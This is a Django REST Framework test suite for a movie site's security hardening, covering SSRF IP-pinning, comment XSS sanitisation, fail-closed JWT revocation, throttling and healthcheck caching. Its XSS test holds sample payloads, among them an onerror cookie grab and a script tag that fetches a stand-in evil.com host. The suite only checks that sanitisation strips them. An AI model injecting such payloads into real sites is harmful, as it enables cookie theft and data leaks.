import time
from unittest.mock import MagicMock, patch

from django.contrib.auth import get_user_model
from django.core.cache import cache
from django.test import RequestFactory, TestCase
from rest_framework import status
from rest_framework.exceptions import AuthenticationFailed
from rest_framework.test import APIClient

from core.authentication import (
    CookieJWTAuthentication,
    _any_revocation_flag_set,
)
from core.models import Movie, Review
from core.services.kkphim_sync_service import KKPhimHttpClient, KKPhimSyncError
from core.views.movies.catalog_views import SearchCatalogThrottle
from core.views.movies.engagement_views import createMovieReview
from core.views.movies.telemetry_views import TelemetryThrottle
from core.views.system_views import _collect_health_status
from core.views.user_views import _sanitize_text

User = get_user_model()


class SecurityAndSREHardeningTests(TestCase):
    """
    Test suite verifying Phase 1 Security & SRE resilience remediations:
    1. SSRF IP-Pinning in Crawler (DNS rebinding prevention)
    2. Stored XSS defense on comments & text sanitization
    3. Fail-Closed security policy on privileged JWT revocation
    4. Search catalog rate limit decoupling
    5. TelemetryThrottle composite identity (NAT/CGNAT fix)
    6. Healthcheck anti-DoS buffering
    """

    def setUp(self):
        self.factory = RequestFactory()
        self.client = APIClient()
        self.user = User.objects.create_user(
            username='viewer_sec',
            email='viewer@example.com',
            password='Password123!',
        )
        self.staff_user = User.objects.create_superuser(
            username='admin_sec',
            email='admin@example.com',
            password='AdminPassword123!',
        )
        self.movie = Movie.objects.create(
            name='Phim Bao Mat',
            slug='phim-bao-mat',
            is_published=True,
        )

    def test_ssrf_ip_pinning_in_crawler_service(self):
        """Crawler get_json uses ssrf_safe_fetch with IP-pinning and aborts on SSRF blocked."""
        crawler = KKPhimHttpClient()

        mock_resp = MagicMock()
        mock_resp.status_code = 200
        mock_resp.json.return_value = {'status': 'success', 'data': {'items': []}}

        with patch('core.services.kkphim_sync_service.validate_kkphim_url', return_value='https://api.example.com/v1/movies'):
            with patch('core.services.security.ssrf_safe_fetch', return_value=mock_resp) as mock_fetch:
                res = crawler.get_json('https://api.example.com/v1/movies')
                self.assertEqual(res.get('status'), 'success')
                self.assertTrue(mock_fetch.called)

            # Khi ssrf_safe_fetch phát hiện IP nội bộ / DNS rebinding -> raise KKPhimSyncError
            with patch('core.services.security.ssrf_safe_fetch', side_effect=ValueError("SSRF_BLOCKED: non-public IP")):
                with self.assertRaises(KKPhimSyncError):
                    crawler.get_json('https://api.example.com/v1/movies')

    def test_comment_xss_sanitization_unclosed_tags(self):
        """Khắc phục lỗi unclosed HTML tags bypass regex lọc bình luận."""
        # 1. Test hàm tiện ích _sanitize_text
        payload_unclosed = '<img src=x onerror=alert(1)'
        sanitized = _sanitize_text(payload_unclosed)
        self.assertNotIn('<img', sanitized)
        self.assertNotIn('onerror', sanitized.replace('&lt;img', ''))

        payload_script = '<script>fetch("http://evil.com/leak")</script>'
        self.assertNotIn('<script>', _sanitize_text(payload_script))

        # 2. Test view gửi bình luận thực tế
        self.client.force_authenticate(user=self.user)
        resp = self.client.post(
            f'/api/movies/{self.movie.slug}/reviews/',
            {
                'rating': 5,
                'comment': 'Phim hay! <img src=x onerror=alert(document.cookie) <svg/onload=alert(1)>',
            },
            format='json',
        )
        self.assertEqual(resp.status_code, status.HTTP_200_OK)

        saved_review = Review.objects.filter(movie=self.movie, user=self.user).first()
        self.assertIsNotNone(saved_review)
        # Kiểm tra comment trong DB tuyệt đối không chứa thẻ <img với handler onerror
        self.assertNotIn('<img src=x onerror=', saved_review.comment)
        self.assertNotIn('<svg/onload=', saved_review.comment)

    def test_fail_closed_jwt_revocation_for_privileged_users(self):
        """Khi Redis security cache bị lỗi kết nối, Staff user áp dụng Fail-Closed (từ chối phiên)."""
        auth = CookieJWTAuthentication()
        mock_token = {'user_id': self.staff_user.id, 'jti': 'test-staff-jti-123'}

        # Regular user fails open
        with patch('core.authentication.get_security_cache', side_effect=Exception("Redis Connection Refused")):
            reg_token = {'user_id': self.user.id, 'jti': 'test-reg-jti-456'}
            # User thường không bị khóa nếu Redis sập
            u = auth.get_user(reg_token)
            self.assertEqual(u.id, self.user.id)

        # Staff user enforces Fail-Closed: ném AuthenticationFailed
        with patch('core.authentication.get_security_cache', side_effect=Exception("Redis Connection Refused")):
            with self.assertRaises(AuthenticationFailed):
                auth.get_user(mock_token)

    def test_telemetry_throttle_nat_cgnat_composite_identity(self):
        """TelemetryThrottle kết hợp IP + User/Session để tránh chặn oan cả mạng NAT/CGNAT."""
        throttle = TelemetryThrottle()

        # Anonymous request with session id
        req_anon = self.factory.post(
            '/api/movies/telemetry/heartbeat/',
            HTTP_X_FORWARDED_FOR='203.0.113.195',
            HTTP_X_SESSION_ID='session_client_abc123',
        )
        req_anon.user = None
        ident_anon = throttle.get_ident(req_anon)
        self.assertIn('s_session_client_abc123', ident_anon)

        # Authenticated user
        req_auth = self.factory.post(
            '/api/movies/telemetry/heartbeat/',
            HTTP_X_FORWARDED_FOR='203.0.113.195',
        )
        req_auth.user = self.user
        ident_auth = throttle.get_ident(req_auth)
        self.assertEqual(ident_auth, f"u_{self.user.id}_203.0.113.195")

    def test_search_catalog_throttle_scope(self):
        """SearchCatalogThrottle chỉ kích hoạt giới hạn khi có query q/keyword."""
        throttle = SearchCatalogThrottle()

        req_catalog = self.factory.get('/api/movies/?genre=hanh-dong&sort=latest')
        view = MagicMock()
        # Không có query tìm kiếm -> không kích hoạt throttle
        self.assertTrue(throttle.allow_request(req_catalog, view))

        req_search = self.factory.get('/api/movies/?q=nguoi+sat')
        # Có query tìm kiếm -> kích hoạt scope 'search'
        self.assertEqual(throttle.scope, 'search')

    def test_health_view_anti_dos_buffering(self):
        """Healthcheck đệm kết quả 3 giây để chống tấn công DoS Disk I/O và DB connection pool."""
        req1 = self.factory.get('/api/health/')
        payload1, code1 = _collect_health_status(req1)
        self.assertEqual(code1, 200)

        # Gọi lại ngay lập tức sẽ nhận kết quả từ cache (không thực thi lại probe)
        with patch('core.views.system_views._check_disk_writable') as mock_disk:
            payload2, code2 = _collect_health_status(req1)
            self.assertEqual(code2, 200)
            mock_disk.assert_not_called()
